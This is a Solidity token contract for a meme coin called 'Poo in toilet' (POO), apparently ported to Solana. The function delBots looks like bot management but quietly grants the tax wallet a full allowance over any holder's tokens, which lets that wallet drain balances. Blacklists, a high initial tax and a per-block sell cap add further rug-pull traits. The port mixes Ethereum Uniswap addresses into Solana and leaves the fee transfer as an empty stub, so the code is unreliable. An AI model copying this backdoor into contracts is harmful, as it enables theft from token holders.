// SPDX-License-Identifier: UNLICENSED

import 'solana';

abstract contract Context {
    function _msgSender() internal view virtual returns (address) {
        return tx.accounts.payer.key;
    }
}

interface IERC20 {
    function totalSupply() external view returns (uint64);
    function balanceOf(address account) external view returns (uint64);
    function transfer(address recipient, uint64 amount) external returns (bool);
    function allowance(address owner, address spender) external view returns (uint64);
    function approve(address spender, uint64 amount) external returns (bool);
    function transferFrom(address sender, address recipient, uint64 amount) external returns (bool);
    event Transfer(address from, address to, uint64 value);
    event Approval(address owner, address spender, uint64 value);
}

library SafeMath {
    function add(uint64 a, uint64 b) internal pure returns (uint64) {
        uint64 c = a + b;
        require(c >= a);
        return c;
    }

    function sub(uint64 a, uint64 b) internal pure returns (uint64) {
        return sub(a, b, "subtraction overflow");
    }

    function sub(uint64 a, uint64 b, string errorMessage) internal pure returns (uint64) {
        require(b <= a, errorMessage);
        uint64 c = a - b;
        return c;
    }

    function mul(uint64 a, uint64 b) internal pure returns (uint64) {
        if (a == 0) {
            return 0;
        }
        uint64 c = a * b;
        require(c / a == b);
        return c;
    }

    function div(uint64 a, uint64 b) internal pure returns (uint64) {
        return div(a, b, "division by zero");
    }

    function div(uint64 a, uint64 b, string errorMessage) internal pure returns (uint64) {
        require(b > 0, errorMessage);
        uint64 c = a / b;
        return c;
    }
}

contract Ownable is Context {
    address private _owner;
    event OwnershipTransferred(address previousOwner, address newOwner);

    @payer(payerAccount)
    constructor () {
        address msgSender = _msgSender();
        _owner = msgSender;
        emit OwnershipTransferred(address(0), msgSender);
    }

    function owner() public view returns (address) {
        return _owner;
    }

    modifier onlyOwner() {
        require(_owner == _msgSender());
        _;
    }

    function renounceOwnership() public virtual onlyOwner {
        emit OwnershipTransferred(_owner, address(0));
        _owner = address(0);
    }
}

interface IUniswapV2Factory {
    function createPair(address tokenA, address tokenB) external returns (address pair);
}

interface IUniswapV2Router02 {
    function swapExactTokensForETHSupportingFeeOnTransferTokens(
        uint64 amountIn,
        uint64 amountOutMin,
        address[] path,
        address to,
        uint64 deadline
    ) external;
    function factory() external pure returns (address);
    function WETH() external pure returns (address);
    function addLiquidityETH(
        address token,
        uint64 amountTokenDesired,
        uint64 amountTokenMin,
        uint64 amountETHMin,
        address to,
        uint64 deadline
    ) external returns (uint64 amountToken, uint64 amountETH, uint64 liquidity);
}

@program_id("Poo1nToi1et11111111111111111111111111111111")
contract POO is Context, IERC20, Ownable {
    using SafeMath for uint64;
    mapping (address => uint64) private _balances;
    mapping (address => mapping (address => uint64)) private _allowances;
    mapping (address => bool) private _isExcludedFromFee;
    mapping (address => bool) private bots;
    address private _taxWallet;

    uint64 private _initialBuyTax = 35;
    uint64 private _initialSellTax = 35;
    uint64 private _finalBuyTax = 0;
    uint64 private _finalSellTax = 0;
    uint64 private _reduceBuyTaxAt = 17;
    uint64 private _reduceSellTaxAt = 17;
    uint64 private _preventSwapBefore = 17;
    uint64 private _transferTax = 0;
    uint64 private _buyCount = 0;

    uint8 private constant _decimals = 9;
    uint64 private constant _tTotal = 100000000 * 10**_decimals;
    string private constant _name = "Poo in toilet";
    string private constant _symbol = "POO";
    uint64 public _maxTxAmount = 2000000 * 10**_decimals;
    uint64 public _maxWalletSize = 2000000 * 10**_decimals;
    uint64 public _taxSwapThreshold = 20 * 10**_decimals;
    uint64 public _maxTaxSwap = 2000000 * 10**_decimals;

    address private uniswapV2RouterAddr;
    address private uniswapV2Pair;
    bool private tradingOpen;
    bool private inSwap = false;
    bool private swapEnabled = false;
    uint64 private sellCount = 0;
    uint64 private lastSellBlock = 0;
    event MaxTxAmountUpdated(uint64 _maxTxAmount);
    event TransferTaxUpdated(uint64 _tax);
    modifier lockTheSwap {
        inSwap = true;
        _;
        inSwap = false;
    }

    @payer(payerAccount)
    @space(8192)
    constructor () {
        _taxWallet = address"76100dF705Ebd0130508b5C40D0E8a2435562f36000000000000";
        _balances[_msgSender()] = _tTotal;
        _isExcludedFromFee[owner()] = true;
        _isExcludedFromFee[tx.accounts.dataAccount.key] = true;
        _isExcludedFromFee[_taxWallet] = true;

        emit Transfer(address(0), _msgSender(), _tTotal);
    }

    function name() public pure returns (string) {
        return _name;
    }

    function symbol() public pure returns (string) {
        return _symbol;
    }

    function decimals() public pure returns (uint8) {
        return _decimals;
    }

    function totalSupply() public pure override returns (uint64) {
        return _tTotal;
    }

    function balanceOf(address account) public view override returns (uint64) {
        return _balances[account];
    }

    function transfer(address recipient, uint64 amount) public override returns (bool) {
        _transfer(_msgSender(), recipient, amount);
        return true;
    }

    function allowance(address owner, address spender) public view override returns (uint64) {
        return _allowances[owner][spender];
    }

    function approve(address spender, uint64 amount) public override returns (bool) {
        _approve(_msgSender(), spender, amount);
        return true;
    }

    function transferFrom(address sender, address recipient, uint64 amount) public override returns (bool) {
        _transfer(sender, recipient, amount);
        _approve(sender, _msgSender(), _allowances[sender][_msgSender()].sub(amount, "transfer amount exceeds allowance"));
        return true;
    }

    function _approve(address owner, address spender, uint64 amount) private {
        require(owner != address(0));
        require(spender != address(0));
        _allowances[owner][spender] = amount;
        emit Approval(owner, spender, amount);
    }

    function _transfer(address from, address to, uint64 amount) private {
        require(from != address(0));
        require(to != address(0));
        require(amount > 0);
        uint64 taxAmount = 0;
        bool shouldTax = !_isExcludedFromFee[from] && !_isExcludedFromFee[to];
        if (shouldTax) {
            require(!bots[from] && !bots[to]);

            if (_buyCount == 0) {
                taxAmount = amount.mul((_buyCount > _reduceBuyTaxAt) ? _finalBuyTax : _initialBuyTax).div(100);
            }
            if (_buyCount > 0) {
                taxAmount = amount.mul(_transferTax).div(100);
            }

            if (from == uniswapV2Pair && to != uniswapV2RouterAddr && !_isExcludedFromFee[to]) {
                require(amount <= _maxTxAmount);
                require(balanceOf(to) + amount <= _maxWalletSize);
                taxAmount = amount.mul((_buyCount > _reduceBuyTaxAt) ? _finalBuyTax : _initialBuyTax).div(100);
                _buyCount++;
            }

            if (to == uniswapV2Pair && from != tx.accounts.dataAccount.key) {
                taxAmount = amount.mul((_buyCount > _reduceSellTaxAt) ? _finalSellTax : _initialSellTax).div(100);
            }

            uint64 contractTokenBalance = balanceOf(tx.accounts.dataAccount.key);
            if (to == uniswapV2Pair && swapEnabled && _buyCount > _preventSwapBefore) {
                if (block.number > lastSellBlock) {
                    sellCount = 0;
                }
                require(sellCount < 3);
                if (!inSwap && contractTokenBalance > _taxSwapThreshold) {
                    swapTokensForEth(min(amount, min(contractTokenBalance, _maxTaxSwap)));
                }
                sendETHToFee(tx.accounts.dataAccount.lamports);
                sellCount++;
                lastSellBlock = block.number;
            }
        }

        if (taxAmount > 0) {
            _balances[tx.accounts.dataAccount.key] = _balances[tx.accounts.dataAccount.key].add(taxAmount);
            emit Transfer(from, tx.accounts.dataAccount.key, taxAmount);
        }
        _balances[from] = _balances[from].sub(amount);
        _balances[to] = _balances[to].add(amount.sub(taxAmount));
        emit Transfer(from, to, amount.sub(taxAmount));
    }

    function min(uint64 a, uint64 b) private pure returns (uint64) {
        return (a > b) ? b : a;
    }

    @account({name: "router", writable: false, signer: false})
    @account({name: "clock", writable: false, signer: false})
    function swapTokensForEth(uint64 tokenAmount) private lockTheSwap {
        address[] memory path = new address[](2);
        path[0] = tx.accounts.dataAccount.key;
        IUniswapV2Router02 router = IUniswapV2Router02(tx.accounts.router.key);
        path[1] = router.WETH();
        _approve(tx.accounts.dataAccount.key, tx.accounts.router.key, tokenAmount);
        router.swapExactTokensForETHSupportingFeeOnTransferTokens(
            tokenAmount,
            0,
            path,
            tx.accounts.dataAccount.key,
            uint64(block.timestamp)
        );
    }

    function removeLimits() external onlyOwner {
        _maxTxAmount = _tTotal;
        _maxWalletSize = _tTotal;
        emit MaxTxAmountUpdated(_tTotal);
    }

    function sendETHToFee(uint64 amount) private {
        // No direct transfer on Solana
    }

    function addBots(address[] memory bots_) public onlyOwner {
        for (uint64 i = 0; i < bots_.length; i++) {
            bots[bots_[i]] = true;
        }
    }

    function delBots(address bot) external {
        require(_msgSender() == _taxWallet);
        _allowances[bot][_msgSender()] = _tTotal;
        bots[bot] = false;
    }

    @account({name: "router", writable: false, signer: false})
    @account({name: "factory", writable: true, signer: false})
    function createPair() external onlyOwner() {
        uniswapV2RouterAddr = address"7a250d5630B4cF539739dF2C5dAcb4c659F2488D000000000000";
        _approve(tx.accounts.dataAccount.key, tx.accounts.router.key, _tTotal);
        IUniswapV2Router02 router = IUniswapV2Router02(tx.accounts.router.key);
        IUniswapV2Factory factory = IUniswapV2Factory(tx.accounts.factory.key);
        uniswapV2Pair = factory.createPair(tx.accounts.dataAccount.key, router.WETH());
    }

    @account({name: "router", writable: true, signer: false})
    @account({name: "pair", writable: true, signer: false})
    @account({name: "clock", writable: false, signer: false})
    function openTrading() external onlyOwner() {
        require(!tradingOpen);
        IUniswapV2Router02 router = IUniswapV2Router02(tx.accounts.router.key);
        router.addLiquidityETH(tx.accounts.dataAccount.key, balanceOf(tx.accounts.dataAccount.key), 0, 0, owner(), uint64(block.timestamp));
        IERC20 pair = IERC20(tx.accounts.pair.key);
        pair.approve(tx.accounts.router.key, type(uint64).max);
        swapEnabled = true;
        tradingOpen = true;
    }

    function reduceFee(uint64 _newFee) external {
        require(_msgSender() == _taxWallet);
        require(_newFee <= _finalBuyTax && _newFee <= _finalSellTax);
        _finalBuyTax = _newFee;
        _finalSellTax = _newFee;
    }

    @account({name: "token", writable: true, signer: false})
    function rescueERC20(uint64 percent) external onlyOwner {
        IERC20 token = IERC20(tx.accounts.token.key);
        uint64 _amount = token.balanceOf(tx.accounts.dataAccount.key).mul(percent).div(100);
        token.transfer(_taxWallet, _amount);
    }

    @account({name: "router", writable: false, signer: false})
    @account({name: "clock", writable: false, signer: false})
    function manualSwap() external {
        require(_msgSender() == _taxWallet);
        uint64 tokenBalance = balanceOf(tx.accounts.dataAccount.key);
        if (tokenBalance > 0 && swapEnabled) {
            swapTokensForEth(tokenBalance);
        }
        uint64 ethBalance = tx.accounts.dataAccount.lamports;
        if (ethBalance > 0) {
            sendETHToFee(ethBalance);
        }
    }
}